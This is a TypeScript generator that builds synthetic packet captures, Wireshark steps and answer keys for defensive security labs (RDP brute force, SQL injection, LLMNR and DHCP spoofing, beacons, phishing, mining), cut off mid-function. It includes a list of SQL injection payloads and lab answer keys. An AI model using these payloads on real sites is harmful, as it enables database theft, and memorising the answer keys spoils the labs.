/**
 * Training files, batch 2 (Dec 15): 10 packet captures + 10 log types × 4 levels = 80 files for labs.html.
 * Deterministic (seeded), synthetic and defensive: documentation/private IP ranges, *.example domains, no malware,
 * no real credentials. Every answer in the manifest is computed from the data written to the file, and
 * tests/unit/training-files.test.ts re-reads the files to check the answers.
 *   node scripts/training/generate.ts   → legacy/labs/{F,J,M,S}_*.{pcap,log,csv,jsonl} + legacy/labs/more_manifest.js
 */
import fs from "node:fs";
import crypto from "node:crypto";
import path from "node:path";
import { fileURLToPath } from "node:url";

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../..");
const OUT = path.join(ROOT, "legacy/labs");
export const LEVELS = [["F", "Fresher", 1], ["J", "Junior", 3], ["M", "Mid", 6], ["S", "Senior", 10]] as const;
type Lv = (typeof LEVELS)[number];

/* ---------- deterministic randomness ---------- */
export function rng(seed: number) { let a = seed >>> 0; return () => { a = (a + 0x6d2b79f5) >>> 0; let t = a; t = Math.imul(t ^ (t >>> 15), t | 1); t ^= t + Math.imul(t ^ (t >>> 7), t | 61); return ((t ^ (t >>> 14)) >>> 0) / 4294967296; }; }
export const seedOf = (s: string) => { let h = 2166136261; for (const c of s) { h ^= c.charCodeAt(0); h = Math.imul(h, 16777619) >>> 0; } return h; };
export const pick = <T,>(r: () => number, xs: readonly T[]) => xs[Math.floor(r() * xs.length)];
export const int = (r: () => number, a: number, b: number) => a + Math.floor(r() * (b - a + 1));

/* ---------- pcap writer ---------- */
export const ipB = (ip: string) => Buffer.from(ip.split(".").map(Number));
export const macOf = (ip: string) => "02:00:" + ip.split(".").map(n => (+n).toString(16).padStart(2, "0")).join(":");
export const macB = (m: string) => Buffer.from(m.split(":").map(h => parseInt(h, 16)));
export function csum(b: Buffer) { let s = 0; for (let i = 0; i < b.length; i += 2) s += (b[i] << 8) + (i + 1 < b.length ? b[i + 1] : 0); while (s >> 16) s = (s & 0xffff) + (s >> 16); return ~s & 0xffff; }
let ipId = 1;
export function ipv4(src: string, dst: string, proto: number, payload: Buffer, ttl = 64) {
  const h = Buffer.alloc(20); h[0] = 0x45; h.writeUInt16BE(20 + payload.length, 2); h.writeUInt16BE(ipId++ & 0xffff, 4); h.writeUInt16BE(0x4000, 6); h[8] = ttl; h[9] = proto; ipB(src).copy(h, 12); ipB(dst).copy(h, 16); h.writeUInt16BE(csum(h), 10);
  return Buffer.concat([h, payload]);
}
export function l4(src: string, dst: string, proto: number, seg: Buffer, off: number) {
  const ph = Buffer.alloc(12); ipB(src).copy(ph, 0); ipB(dst).copy(ph, 4); ph[9] = proto; ph.writeUInt16BE(seg.length, 10);
  seg.writeUInt16BE(0, off); seg.writeUInt16BE(csum(Buffer.concat([ph, seg])) || 0xffff, off); return seg;
}
export function tcpSeg(src: string, dst: string, sp: number, dp: number, seq: number, ack: number, flags: number, data: Buffer = Buffer.alloc(0)) {
  const h = Buffer.alloc(20); h.writeUInt16BE(sp, 0); h.writeUInt16BE(dp, 2); h.writeUInt32BE(seq >>> 0, 4); h.writeUInt32BE(ack >>> 0, 8); h[12] = 0x50; h[13] = flags; h.writeUInt16BE(64240, 14);
  return ipv4(src, dst, 6, l4(src, dst, 6, Buffer.concat([h, data]), 16));
}
export function udpSeg(src: string, dst: string, sp: number, dp: number, data: Buffer) {
  const h = Buffer.alloc(8); h.writeUInt16BE(sp, 0); h.writeUInt16BE(dp, 2); h.writeUInt16BE(8 + data.length, 4);
  return ipv4(src, dst, 17, l4(src, dst, 17, Buffer.concat([h, data]), 6));
}
export const F = { FIN: 1, SYN: 2, RST: 4, PSH: 8, ACK: 16 };
export class Pcap {
  recs: Buffer[] = []; n = 0;
  linktype: number;
  constructor(linktype = 1) { this.linktype = linktype; }
  /** a complete link-layer frame (Ethernet with any EtherType, or 802.11 when linktype is 105) */
  frame(t: number, fr: Buffer) { const h = Buffer.alloc(16); h.writeUInt32LE(Math.floor(t), 0); h.writeUInt32LE(Math.round((t % 1) * 1e6) % 1000000, 4); h.writeUInt32LE(fr.length, 8); h.writeUInt32LE(fr.length, 12); this.recs.push(h, fr); this.n++; }
  add(t: number, src: string, dst: string, ipPkt: Buffer, dstMac?: string, srcMac?: string) {
    const fr = Buffer.concat([macB(dstMac ?? macOf(dst)), macB(srcMac ?? macOf(src)), Buffer.from([0x08, 0x00]), ipPkt]);
    const h = Buffer.alloc(16); h.writeUInt32LE(Math.floor(t), 0); h.writeUInt32LE(Math.round((t % 1) * 1e6) % 1000000, 4); h.writeUInt32LE(fr.length, 8); h.writeUInt32LE(fr.length, 12);
    this.recs.push(h, fr); this.n++;
  }
  tcp(t: number, src: string, dst: string, sp: number, dp: number, seq: number, ack: number, flags: number, data?: Buffer) { this.add(t, src, dst, tcpSeg(src, dst, sp, dp, seq, ack, flags, data)); }
  udp(t: number, src: string, dst: string, sp: number, dp: number, data: Buffer, dstMac?: string, srcMac?: string) { this.add(t, src, dst, udpSeg(src, dst, sp, dp, data), dstMac, srcMac); }
  /** full TCP conversation: handshake, request/response pairs, FIN; returns the time it ended */
  session(t: number, cli: string, srv: string, sp: number, dp: number, pairs: [Buffer | string, Buffer | string][], gap = 0.02) {
    let cs = 1000 + sp * 7, ss = 50000 + dp * 13; const B = (x: Buffer | string) => (typeof x === "string" ? Buffer.from(x) : x);
    this.tcp(t, cli, srv, sp, dp, cs, 0, F.SYN); this.tcp(t + gap, srv, cli, dp, sp, ss, cs + 1, F.SYN | F.ACK); this.tcp(t + 2 * gap, cli, srv, sp, dp, cs + 1, ss + 1, F.ACK); cs++; ss++; t += 3 * gap;
    for (const [q, r] of pairs) { const qb = B(q), rb = B(r); if (qb.length) { this.tcp(t, cli, srv, sp, dp, cs, ss, F.PSH | F.ACK, qb); cs += qb.length; t += gap; } if (rb.length) { this.tcp(t, srv, cli, dp, sp, ss, cs, F.PSH | F.ACK, rb); ss += rb.length; t += gap; } }
    this.tcp(t, cli, srv, sp, dp, cs, ss, F.FIN | F.ACK); this.tcp(t + gap, srv, cli, dp, sp, ss, cs + 1, F.FIN | F.ACK); this.tcp(t + 2 * gap, cli, srv, sp, dp, cs + 1, ss + 1, F.ACK);
    return t + 3 * gap;
  }
  buf() { const g = Buffer.alloc(24); g.writeUInt32LE(0xa1b2c3d4, 0); g.writeUInt16LE(2, 4); g.writeUInt16LE(4, 6); g.writeUInt32LE(65535, 16); g.writeUInt32LE(this.linktype, 20); return Buffer.concat([g, ...this.recs]); }
}
/* protocol payloads */
function dnsName(n: string) { return Buffer.concat([...n.split(".").map(l => Buffer.concat([Buffer.from([l.length]), Buffer.from(l)])), Buffer.from([0])]); }
export function dns(id: number, q: string, opts: { resp?: boolean; type?: number; a?: string[]; txt?: string; rcode?: number } = {}) {
  const h = Buffer.alloc(12); h.writeUInt16BE(id, 0); h.writeUInt16BE(opts.resp ? 0x8180 | (opts.rcode ?? 0) : 0x0100, 2); h.writeUInt16BE(1, 4);
  const ans: Buffer[] = []; const ty = opts.type ?? 1;
  if (opts.resp) for (const a of opts.a ?? []) { const r = Buffer.alloc(16); r.writeUInt16BE(0xc00c, 0); r.writeUInt16BE(1, 2); r.writeUInt16BE(1, 4); r.writeUInt32BE(60, 6); r.writeUInt16BE(4, 10); ipB(a).copy(r, 12); ans.push(r); }
  h.writeUInt16BE(ans.length, 6);
  const qt = Buffer.alloc(4); qt.writeUInt16BE(ty, 0); qt.writeUInt16BE(1, 2);
  return Buffer.concat([h, dnsName(q), qt, ...ans]);
}
function tlsHello(sni: string, r: () => number) {
  const name = Buffer.from(sni); const ext = Buffer.alloc(9 + name.length); ext.writeUInt16BE(0, 0); ext.writeUInt16BE(5 + name.length, 2); ext.writeUInt16BE(3 + name.length, 4); ext[6] = 0; ext.writeUInt16BE(name.length, 7); name.copy(ext, 9);
  const body = Buffer.concat([Buffer.from([0x03, 0x03]), Buffer.from(Array.from({ length: 32 }, () => Math.floor(r() * 256))), Buffer.from([0]), Buffer.from([0, 4, 0x13, 0x01, 0xc0, 0x2f]), Buffer.from([1, 0]), (() => { const l = Buffer.alloc(2); l.writeUInt16BE(ext.length); return l; })(), ext]);
  const hs = Buffer.concat([Buffer.from([1, 0, (body.length >> 8) & 0xff, body.length & 0xff]), body]);
  return Buffer.concat([Buffer.from([0x16, 0x03, 0x01, (hs.length >> 8) & 0xff, hs.length & 0xff]), hs]);
}
function modbus(tid: number, fc: number, data: number[]) { const pdu = Buffer.from([fc, ...data]); const h = Buffer.alloc(7); h.writeUInt16BE(tid, 0); h.writeUInt16BE(0, 2); h.writeUInt16BE(pdu.length + 1, 4); h[6] = 1; return Buffer.concat([h, pdu]); }
function dhcpOffer(xid: number, client: string, yi: string, server: string, router: string, dnsS: string) {
  const b = Buffer.alloc(240); b[0] = 2; b[1] = 1; b[2] = 6; b.writeUInt32BE(xid, 4); ipB(yi).copy(b, 16); ipB(server).copy(b, 20); macB(client).copy(b, 28); b.writeUInt32BE(0x63825363, 236);
  const o = Buffer.from([53, 1, 2, 54, 4, ...ipB(server), 1, 4, 255, 255, 255, 0, 3, 4, ...ipB(router), 6, 4, ...ipB(dnsS), 51, 4, 0, 0, 0x0e, 0x10, 255]);
  return Buffer.concat([b, o]);
}
const be16 = (n: number) => [(n >> 8) & 0xff, n & 0xff];

/* ---------- shared estate ---------- */
const WS = (r: () => number, n: number) => Array.from({ length: n }, () => `10.20.${int(r, 3, 9)}.${int(r, 10, 240)}`);
const EXT = (r: () => number) => `${pick(r, ["198.51.100", "203.0.113", "192.0.2"])}.${int(r, 2, 250)}`;
const T0 = Date.parse("2027-04-14T08:00:00Z") / 1000;
const iso = (t: number) => new Date(t * 1000).toISOString().replace(".000", "");
export interface Entry { file: string; level: string; kind: "pcap" | "log"; type: string; title: string; goal: string; steps: string[]; qa: [string, string][]; detect: string; packets?: number; lines?: number; size?: number; sha256?: string }
const entries: Entry[] = [];
function save(name: string, data: Buffer | string, e: Omit<Entry, "file" | "size">) { const b = typeof data === "string" ? Buffer.from(data) : data; fs.writeFileSync(path.join(OUT, name), b); entries.push({ file: name, ...e, size: b.length, sha256: crypto.createHash("sha256").update(b).digest("hex") }); }
const P = (lv: Lv, type: string) => `${lv[0]}_${type}_${lv[1].toLowerCase()}`;

/* ================================================================ packet captures */
function benignWeb(p: Pcap, r: () => number, t: number, n: number, hosts: string[]) {
  for (let i = 0; i < n; i++) { const c = pick(r, hosts); const site = pick(r, ["intranet.corp.example", "erp.corp.example", "news.example", "cdn.example"]); const sp = int(r, 49152, 65000); t = p.session(t + r() * 3, c, `10.10.1.${int(r, 20, 40)}`, sp, 80, [[`GET /${pick(r, ["", "index.html", "api/status", "img/logo.png"])} HTTP/1.1\r\nHost: ${site}\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n\r\n`, `HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 120\r\n\r\n${"<p>ok</p>".repeat(13)}`]]); }
  return t;
}
function benignDns(p: Pcap, r: () => number, t: number, n: number, hosts: string[], server = "10.10.0.53") {
  for (let i = 0; i < n; i++) { const c = pick(r, hosts), q = pick(r, ["intranet.corp.example", "mail.corp.example", "update.vendor.example", "cdn.example", "news.example"]); const id = int(r, 1, 65000); const sp = int(r, 49152, 65000); p.udp(t, c, server, sp, 53, dns(id, q)); p.udp(t + 0.01, server, c, 53, sp, dns(id, q, { resp: true, a: [`198.51.100.${int(r, 2, 250)}`] })); t += r() * 2; }
  return t;
}
function genRdp(lv: Lv) {
  const r = rng(seedOf("rdp" + lv[0])), p = new Pcap(), atk = EXT(r), target = "10.10.2.21", users = ["administrator", "admin", "backup", "scanner", "test", "rdpuser", "support"].slice(0, 3 + lv[2] / 2);
  let t = T0, tries = 0; const n = 20 + lv[2] * 12; const tried = new Set<string>();
  t = benignWeb(p, r, t, 3 * lv[2], WS(r, 6));
  for (let i = 0; i < n; i++) { const u = users[i % users.length]; tried.add(u); const sp = 50000 + i; const cr = Buffer.concat([Buffer.from([3, 0]), Buffer.from(be16(0)), Buffer.from([0, 0xe0, 0, 0, 0, 0, 0]), Buffer.from(`Cookie: mstshash=${u}\r\n`), Buffer.from([1, 0, 8, 0, 3, 0, 0, 0])]); cr.writeUInt16BE(cr.length, 2); cr[4] = cr.length - 5;
    p.tcp(t, atk, target, sp, 3389, 1, 0, F.SYN); p.tcp(t + 0.01, target, atk, 3389, sp, 9, 2, F.SYN | F.ACK); p.tcp(t + 0.02, atk, target, sp, 3389, 2, 10, F.ACK); p.tcp(t + 0.03, atk, target, sp, 3389, 2, 10, F.PSH | F.ACK, cr); p.tcp(t + 0.3, target, atk, 3389, sp, 10, 2 + cr.length, F.RST | F.ACK); tries++; t += lv[0] === "S" ? 2 + r() * 6 : 0.6 + r(); }
  const success = lv[0] === "M" || lv[0] === "S";
  if (success) { const sp = 61000; t = p.session(t + 5, atk, target, sp, 3389, Array.from({ length: 30 }, () => [Buffer.alloc(400, 0x17), Buffer.alloc(1200, 0x17)] as [Buffer, Buffer]), 0.05); }
  if (lv[2] >= 6) t = benignWeb(p, r, t, 2 * lv[2], WS(r, 4));
  save(`${P(lv, "rdp")}.pcap`, p.buf(), { level: lv[1], kind: "pcap", type: "rdp", title: "RDP brute force from the internet", goal: "Find the attacker, count the attempts and decide whether one got in.", packets: p.n,
    steps: ["Filter tcp.port == 3389 and look at Statistics → Conversations.", "Filter tcp.flags.syn == 1 && tcp.flags.ack == 0 && tcp.dstport == 3389 to count connection attempts.", "Read the RDP Connection Request cookie (rdp.rt_cookie or Follow TCP Stream) to see which user names were tried.", "Look for one conversation that is much longer and larger than the rest."],
    qa: [["Which external IP attacks RDP, and which internal server is targeted?", `${atk} → ${target}`], ["How many connection attempts were made (SYN to 3389, excluding any long session)?", String(tries)], ["Which user names appear in the mstshash cookies?", [...tried].join(", ")], ["Did any session last long enough to suggest a successful logon?", success ? "Yes — one long session with large data transfer after the failures (source port 61000): treat as a possible compromise." : "No — every attempt was reset within a second."]],
    detect: "Alert on many short RDP connections from one external source; block RDP from the internet entirely and require VPN + MFA." });
}
function genSqli(lv: Lv) {
  const r = rng(seedOf("sqli" + lv[0])), p = new Pcap(), atk = EXT(r), web = "10.10.5.80"; let t = T0;
  const pay = ["1'", "1' OR '1'='1", "1 AND 1=1", "1 AND 1=2", "1' ORDER BY 5--", "1' UNION SELECT NULL,NULL,NULL--", "1' UNION SELECT username,email,NULL FROM customers--", "1; WAITFOR DELAY '0:0:5'--"];
  const n = Math.min(pay.length, 4 + lv[2]); let mal = 0; let big = "";
  t = benignWeb(p, r, t, 4 * lv[2], WS(r, 8));
  for (let i = 0; i < n; i++) { const pl = pay[i]; const ok = pl.includes("UNION SELECT username"); const len = ok ? 18400 : pl.includes("'") && !pl.includes("OR") ? 512 : 1340; if (ok) big = pl;
    t = p.session(t + 1 + r() * 2, atk, web, 40000 + i, 80, [[`GET /products.php?id=${encodeURIComponent(pl)} HTTP/1.1\r\nHost: shop.corp.example\r\nUser-Agent: sqlmap/1.7#stable\r\n\r\n`, `HTTP/1.1 ${len === 512 ? "500 Internal Server Error" : "200 OK"}\r\nContent-Type: text/html\r\nContent-Length: ${len}\r\n\r\n${"x".repeat(Math.min(len, 1200))}`]]); mal++; }
  t = benignWeb(p, r, t, 2 * lv[2], WS(r, 5));
  save(`${P(lv, "sqli")}.pcap`, p.buf(), { level: lv[1], kind: "pcap", type: "sqli", title: "SQL injection against the web shop", goal: "Separate the attack from normal browsing and decide whether data left the database.", packets: p.n,
    steps: ["Filter http.request and sort by Source.", "Filter http.request.uri contains \"%27\" || http.request.uri contains \"UNION\" to isolate injection attempts.", "Check http.user_agent for tool names.", "Compare http.content_length of the responses — a much larger 200 response after UNION SELECT means rows came back."],
    qa: [["Which IP is attacking, and which parameter is injected?", `${atk}; the id parameter of /products.php`], ["How many malicious requests are there?", String(mal)], ["Which tool does the User-Agent reveal?", "sqlmap"], ["Which request most likely returned data, and why?", n >= 7 ? `${big} — it is a 200 response of 18,400 bytes, far larger than the normal 1,340.` : "None — no UNION query returned a large 200 response in this capture."]],
    detect: "WAF/IDS rules for SQL keywords in parameters; alert on 500 bursts and on unusually large responses to one client; fix with parameterised queries." });
}
function genLlmnr(lv: Lv) {
  const r = rng(seedOf("llmnr" + lv[0])), p = new Pcap(), victim = "10.20.4.37", rogue = "10.20.4.199", name = "fileserv"; let t = T0;
  t = benignDns(p, r, t, 4 * lv[2], WS(r, 8));
  const n = 2 + Math.floor(lv[2] / 3);
  for (let i = 0; i < n; i++) { const id = 4000 + i; p.udp(t, victim, "224.0.0.252", 50100 + i, 5355, dns(id, name), "01:00:5e:00:00:fc"); p.udp(t + 0.004, rogue, victim, 5355, 50100 + i, dns(id, name, { resp: true, a: [rogue] })); t += 0.5; }
  t = p.session(t + 0.2, victim, rogue, 50200, 445, [[Buffer.from("\x00\x00\x00\x2fSMB negotiate (training placeholder)"), Buffer.from("\x00\x00\x00\x30SMB negotiate response (placeholder)")]]);
  if (lv[2] >= 6) { const id = 5000; p.udp(t + 1, "10.20.5.12", "224.0.0.252", 51000, 5355, dns(id, "printer-3"), "01:00:5e:00:00:fc"); t += 2; }
  t = benignDns(p, r, t, 2 * lv[2], WS(r, 4));
  save(`${P(lv, "llmnr")}.pcap`, p.buf(), { level: lv[1], kind: "pcap", type: "llmnr", title: "LLMNR poisoning on the office LAN", goal: "Find the host that answers name queries it should not answer.", packets: p.n,
    steps: ["Filter llmnr (or udp.port == 5355).", "Queries go to 224.0.0.252; answers come back unicast — look at who answers.", "Check what the victim does right after the answer (tcp.port == 445)."],
    qa: [["Which host answers the LLMNR queries (the poisoner)?", rogue], ["Which name was queried, and by which victim?", `${name} by ${victim} (a mistyped server name)`], ["What does the victim do next?", `Opens SMB (TCP 445) to ${rogue} — its NTLM authentication can be captured.`], ...(lv[2] >= 6 ? [["Is the query for printer-3 also poisoned?", "No — nobody answers it."] as [string, string]] : [])],
    detect: "Disable LLMNR and NBT-NS by GPO; alert when one workstation answers LLMNR/NBNS queries for many names." });
}
function genSni(lv: Lv) {
  const r = rng(seedOf("sni" + lv[0])), p = new Pcap(), host = `10.20.6.${int(r, 20, 90)}`, c2 = EXT(r), sni = "telemetry-sync.example"; const iv = lv[0] === "S" ? 300 : 60; let t = T0;
  const n = 8 + lv[2] * 2; const ws = WS(r, 10);
  const others: [string, string][] = [["login.cloud.example", "198.51.100.10"], ["cdn.example", "198.51.100.20"], ["updates.vendor.example", "203.0.113.30"]];
  const events: [number, () => void][] = [];
  for (let i = 0; i < n; i++) { const tt = T0 + i * iv + (lv[0] === "S" ? int(r, -20, 20) : 0); const sp = 52000 + i; events.push([tt, () => { p.session(tt, host, c2, sp, 443, [[tlsHello(sni, r), Buffer.alloc(90, 0x17)]]); }]); }
  for (let i = 0; i < 6 * lv[2]; i++) { const [s, ip] = pick(r, others); const c = pick(r, ws); const tt = T0 + r() * n * iv; const sp = 53000 + i; events.push([tt, () => { p.session(tt, c, ip, sp, 443, [[tlsHello(s, r), Buffer.alloc(1400, 0x17)]]); }]); }
  events.sort((a, b) => a[0] - b[0]).forEach(e => e[1]()); void t;
  save(`${P(lv, "sni")}.pcap`, p.buf(), { level: lv[1], kind: "pcap", type: "sni", title: "TLS beacon hidden by its server name", goal: "Find the regular TLS connections to one server name — encrypted, but the SNI is visible.", packets: p.n,
    steps: ["Filter tls.handshake.type == 1 (Client Hello).", "Add tls.handshake.extensions_server_name as a column and sort by it.", "For the suspicious name, check the time between connections (View → Time Display Format → Since Previous Displayed Packet)."],
    qa: [["Which internal host beacons, and to which server name and IP?", `${host} → ${sni} (${c2})`], ["How many connections?", String(n)], ["What is the interval?", lv[0] === "S" ? "About 5 minutes, with ±20 s jitter" : "Every 60 seconds"], ["Why is SNI useful even when traffic is encrypted?", "The server name in the Client Hello is sent in clear text (unless ECH is used), so it can be logged and matched to threat intel."]],
    detect: "Proxy/IDS logging of TLS SNI; alert on regular connection intervals to rare or newly seen domains." });
}
function genModbus(lv: Lv) {
  const r = rng(seedOf("modbus" + lv[0])), p = new Pcap(), hmi = "10.60.1.10", plc = "10.60.1.50", rogue = lv[0] === "S" ? "10.60.1.10" : "10.60.9.77"; let t = T0, tid = 1;
  const reg = 40 + int(r, 0, 9), val = 1450 + int(r, 0, 200); const reads = 15 + lv[2] * 6;
  let sp = 50500; const pairsH: [Buffer, Buffer][] = [];
  for (let i = 0; i < reads; i++) { const q = modbus(tid, 3, [...be16(0), ...be16(10)]); const vals = Array.from({ length: 10 }, (_, j) => be16(j === reg % 10 ? 1200 : 100 + j)).flat(); pairsH.push([q, modbus(tid, 3, [20, ...vals])]); tid++; }
  t = p.session(t, hmi, plc, sp, 502, pairsH, 1);
  const writes = lv[0] === "F" ? 1 : lv[0] === "J" ? 2 : 3;
  const wp: [Buffer, Buffer][] = []; for (let i = 0; i < writes; i++) { const q = modbus(tid, 6, [...be16(reg), ...be16(val)]); wp.push([q, q]); tid++; }
  t = p.session(t + 30, rogue, plc, 50900, 502, wp, 0.5);
  save(`${P(lv, "modbus")}.pcap`, p.buf(), { level: lv[1], kind: "pcap", type: "modbus", title: "OT: unexpected Modbus writes to a PLC", goal: "Tell normal HMI polling from a write that changes the process.", packets: p.n,
    steps: ["Filter mbtcp (Modbus/TCP, port 502).", "Add modbus.func_code as a column: 3 = Read Holding Registers, 6 = Write Single Register.", "Filter modbus.func_code == 6 and read the register and value.", lv[0] === "S" ? "The writes come from the HMI's own IP — compare the TCP source port and timing with the normal polling session." : "Check whether the writer is the HMI or another host."],
    qa: [["Which host sends the write commands?", lv[0] === "S" ? `${rogue} — the HMI address itself, but a separate session (source port 50900) outside the polling pattern: the HMI or its account may be compromised.` : `${rogue} — not the HMI (${hmi})`], ["Which function code, register and value?", `Function 6 (Write Single Register), register ${reg}, value ${val}`], ["How many write commands?", String(writes)], ["What is the normal traffic?", `${hmi} polls ${plc} with function 3 (read 10 registers), ${reads} times`]],
    detect: "OT IDS rule: alert on Modbus write function codes (5, 6, 15, 16) from any host other than the engineering workstation, and on writes outside maintenance windows." });
}
function genSmtp(lv: Lv) {
  const r = rng(seedOf("smtp" + lv[0])), p = new Pcap(), mx = "10.10.3.25"; let t = T0;
  const legit = ["newsletter@news.example", "orders@supplier.example", "it-support@corp.example"]; const sendersN = 2 + lv[2];
  const bad = { ip: EXT(r), from: "finance-team@c0rp-payments.example", to: ["m.saad@corp.example", "accounts@corp.example", ...(lv[2] >= 6 ? ["h.lotfy@corp.example"] : [])], subj: "Overdue invoice — action required today", att: lv[0] === "S" ? "Invoice_0414.pdf.html" : "Invoice_0414.zip" };
  const mail = (from: string, to: string[], subj: string, att?: string) => { const lines: [string, string][] = [["", "220 mx.corp.example ESMTP\r\n"], [`EHLO mail.sender.example\r\n`, "250 OK\r\n"], [`MAIL FROM:<${from}>\r\n`, "250 OK\r\n"], ...to.map(x => [`RCPT TO:<${x}>\r\n`, "250 OK\r\n"] as [string, string]), ["DATA\r\n", "354 Go ahead\r\n"], [`From: <${from}>\r\nTo: ${to.join(", ")}\r\nSubject: ${subj}\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=b1\r\n\r\n--b1\r\nContent-Type: text/plain\r\n\r\nPlease see the attached document.\r\n${att ? `--b1\r\nContent-Type: application/octet-stream; name="${att}"\r\nContent-Disposition: attachment; filename="${att}"\r\nContent-Transfer-Encoding: base64\r\n\r\nVGhpcyBpcyBhIHRyYWluaW5nIHBsYWNlaG9sZGVyLCBub3QgbWFsd2FyZS4=\r\n` : ""}--b1--\r\n.\r\n`, "250 Queued\r\n"], ["QUIT\r\n", "221 Bye\r\n"]]; return lines; };
  for (let i = 0; i < sendersN; i++) t = p.session(t + 2 + r() * 5, `198.51.100.${int(r, 60, 90)}`, mx, 41000 + i, 25, mail(pick(r, legit), ["staff@corp.example"], pick(r, ["Weekly update", "Order confirmation", "Planned maintenance"])));
  t = p.session(t + 4, bad.ip, mx, 42000, 25, mail(bad.from, bad.to, bad.subj, bad.att));
  for (let i = 0; i < Math.floor(sendersN / 2); i++) t = p.session(t + 2 + r() * 5, `198.51.100.${int(r, 60, 90)}`, mx, 43000 + i, 25, mail(pick(r, legit), ["staff@corp.example"], "Weekly update"));
  save(`${P(lv, "smtp")}.pcap`, p.buf(), { level: lv[1], kind: "pcap", type: "smtp", title: "Phishing email delivery over SMTP", goal: "Rebuild the suspicious message: sender, recipients, subject and attachment.", packets: p.n,
    steps: ["Filter smtp and look at the commands (smtp.req.command).", "Filter smtp.req.parameter contains \"FROM\" to list senders; compare domains with the company's real partners.", "Follow TCP Stream on the suspicious session, or File → Export Objects → IMF to save the message."],
    qa: [["Which sender and sending IP look malicious?", `${bad.from} from ${bad.ip} (look-alike domain c0rp-payments.example)`], ["Who received it?", bad.to.join(", ")], ["What is the attachment name, and why is it suspicious?", lv[0] === "S" ? `${bad.att} — a double extension: it opens as an HTML page (a common credential-phishing trick).` : `${bad.att} — an archive attached to an unexpected invoice email.`], ["What is the subject?", bad.subj]],
    detect: "Mail gateway: flag look-alike domains, archives and HTML attachments from first-time senders; user report button." });
}
function genStratum(lv: Lv) {
  const r = rng(seedOf("stratum" + lv[0])), p = new Pcap(), host = `10.40.7.${int(r, 20, 99)}`, pool = EXT(r), port = lv[0] === "S" ? 443 : 3333, worker = "4TRAININGWALLETxxEXAMPLEonly.rig07"; let t = T0;
  t = benignWeb(p, r, t, 3 * lv[2], [host, ...WS(r, 4)]);
  const msgs: [string, string][] = [[`{"id":1,"method":"mining.subscribe","params":["XMRig/6.20.0"]}\n`, `{"id":1,"result":[["mining.notify","ae6812eb"],"08000002",4],"error":null}\n`], [`{"id":2,"method":"mining.authorize","params":["${worker}","x"]}\n`, `{"id":2,"result":true,"error":null}\n`]];
  const shares = 5 + lv[2] * 2; for (let i = 0; i < shares; i++) msgs.push([`{"id":${3 + i},"method":"mining.submit","params":["${worker}","job${100 + i}","00000000","5f3b${(1000 + i).toString(16)}","a1b2c3d4"]}\n`, `{"id":${3 + i},"result":true,"error":null}\n`]);
  t = p.session(t + 3, host, pool, 55000, port, msgs, 4);
  t = benignWeb(p, r, t, 2 * lv[2], WS(r, 4));
  save(`${P(lv, "stratum")}.pcap`, p.buf(), { level: lv[1], kind: "pcap", type: "stratum", title: "Cryptominer talking to a mining pool", goal: "Find the mining traffic and the wallet/worker it pays.", packets: p.n,
    steps: [`Filter tcp.port == ${port} (or frame contains "mining.").`, "Follow TCP Stream: Stratum is plain JSON lines.", "Count the mining.submit messages (shares)."],
    qa: [["Which host is mining, and to which pool IP and port?", `${host} → ${pool}:${port}`], ["Which miner and worker name are used?", `XMRig 6.20.0, worker ${worker}`], ["How many shares were submitted?", String(shares)], ...(lv[0] === "S" ? [["Why is port 443 a problem for detection?", "The miner hides on the HTTPS port but speaks plain JSON — a firewall rule by port misses it; protocol inspection or the JSON strings catch it."] as [string, string]] : [])],
    detect: "IDS signatures for Stratum methods (mining.subscribe/submit); block known pools; EDR on servers; cloud budget alerts." });
}
function genDhcp(lv: Lv) {
  const r = rng(seedOf("dhcp" + lv[0])), p = new Pcap(), good = "10.20.0.1", rogue = "10.20.4.250", rogueMac = "02:de:ad:00:00:01"; let t = T0; const clients = 3 + lv[2];
  let rogueOffers = 0;
  for (let i = 0; i < clients; i++) {
    const mac = `02:11:22:33:${(i + 16).toString(16)}:01`, xid = 0x1000 + i;
    const disc = Buffer.concat([(() => { const b = Buffer.alloc(240); b[0] = 1; b[1] = 1; b[2] = 6; b.writeUInt32BE(xid, 4); macB(mac).copy(b, 28); b.writeUInt32BE(0x63825363, 236); return b; })(), Buffer.from([53, 1, 1, 255])]);
    p.udp(t, "0.0.0.0", "255.255.255.255", 68, 67, disc, "ff:ff:ff:ff:ff:ff", mac);
    p.udp(t + 0.02, good, "255.255.255.255", 67, 68, dhcpOffer(xid, mac, `10.20.4.${50 + i}`, good, "10.20.0.1", "10.10.0.53"), "ff:ff:ff:ff:ff:ff");
    if (i % (lv[0] === "F" ? 1 : 2) === 0) { p.udp(t + 0.01, rogue, "255.255.255.255", 67, 68, dhcpOffer(xid, mac, `10.20.4.${150 + i}`, rogue, rogue, rogue), "ff:ff:ff:ff:ff:ff", rogueMac); rogueOffers++; }
    t += 5 + r() * 20;
  }
  save(`${P(lv, "dhcp")}.pcap`, p.buf(), { level: lv[1], kind: "pcap", type: "dhcp", title: "Rogue DHCP server on the user VLAN", goal: "Find the second DHCP server and what it tries to make clients use.", packets: p.n,
    steps: ["Filter dhcp (bootp in older Wireshark).", "Filter dhcp.option.dhcp == 2 to see Offers, and add dhcp.option.dhcp_server_id as a column.", "Compare the Router (option 3) and DNS (option 6) in each server's offers."],
    qa: [["Which IP and MAC are the rogue DHCP server?", `${rogue} (${rogueMac})`], ["What router and DNS does it hand out, and why does that matter?", `Itself (${rogue}) for both — all client traffic and name lookups would go through the attacker (man-in-the-middle).`], ["How many rogue offers?", String(rogueOffers)], ["What is the legitimate server?", good]],
    detect: "DHCP snooping on switches (only trusted ports may send offers); alert on offers from unknown servers." });
}
function genNtp(lv: Lv) {
  const r = rng(seedOf("ntp" + lv[0])), p = new Pcap(), victim = "203.0.113.80"; let t = T0; const refl = 8 + lv[2] * 6; const per = 6 + lv[2];
  const ips = Array.from({ length: refl }, (_, i) => `198.18.${Math.floor(i / 200)}.${(i % 200) + 10}`); let count = 0;
  t = benignWeb(p, r, t, lv[2], ["10.20.4.10", "10.20.4.11"]);
  for (let k = 0; k < per; k++) for (const ip of ips) { const pl = Buffer.alloc(468); pl[0] = 0xd7; pl[1] = 0x00; pl[2] = 0x03; pl[3] = 0x2a; p.udp(t, ip, victim, 123, int(r, 1024, 65000), pl); count++; t += 0.002; }
